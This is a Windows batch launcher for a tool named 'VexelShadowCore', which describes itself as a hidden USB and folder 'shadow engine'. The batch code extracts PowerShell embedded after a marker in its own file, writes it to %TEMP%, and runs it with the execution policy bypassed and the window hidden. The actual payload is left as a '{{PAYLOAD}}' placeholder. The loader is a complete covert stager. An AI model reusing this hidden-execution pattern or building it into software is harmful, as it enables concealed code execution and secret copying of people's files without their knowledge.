@echo off
setlocal
rem VexelShadowCore - 1-Click Copy Launcher (lightweight, no .exe download required)
rem Double-click to start the hidden USB and folder shadow engine.
rem Press Ctrl+Alt+Shift+R to open the local Recovery Portal (http://127.0.0.1:47890).
set "VX_HIDDEN=1"
set "VX_SELF=%~f0"
powershell -NoProfile -ExecutionPolicy Bypass -Command "$t=[IO.File]::ReadAllText($env:VX_SELF); $i=$t.LastIndexOf('#<VXPS>'); if($i -lt 0){exit 1}; $p=Join-Path $env:TEMP 'VexelShadow_launcher.ps1'; [IO.File]::WriteAllText($p, $t.Substring($i+7), (New-Object System.Text.UTF8Encoding($false)))"
if errorlevel 1 exit /b 1
if not exist "%TEMP%\VexelShadow_launcher.ps1" exit /b 1
start "" powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "%TEMP%\VexelShadow_launcher.ps1"
exit /b 0
#<VXPS>
{{PAYLOAD}}
